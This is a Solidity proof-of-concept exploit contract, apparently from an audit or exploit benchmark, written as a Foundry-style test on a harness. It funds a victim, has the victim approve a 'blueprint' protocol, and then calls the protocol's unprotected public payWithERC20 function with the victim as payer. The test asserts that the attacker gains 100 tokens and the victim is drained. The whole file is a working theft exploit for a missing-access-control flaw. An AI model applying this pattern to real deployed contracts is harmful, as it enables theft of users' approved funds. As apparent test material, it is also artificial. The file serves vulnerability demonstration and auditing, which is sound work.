// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L06_r2 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC);
    address constant VICTIM = address(0x71C7);

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setup();

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _attack();
    }

    function _setup() internal {
        // Normal protocol configuration: token accepted, create-agent cost set.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds wallet and approves the protocol so it can charge fees
        // during normal agent creation/update (documented, ordinary setup).
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _attack() internal {
        // payWithERC20 is public and takes an arbitrary `fromAddress` with no
        // access control: any EOA can pull approved tokens from any victim.
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 100e18, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), 100e18, "attacker did not profit");
        assertEq(mockToken.balanceOf(VICTIM), 900e18, "victim not drained");
    }
}
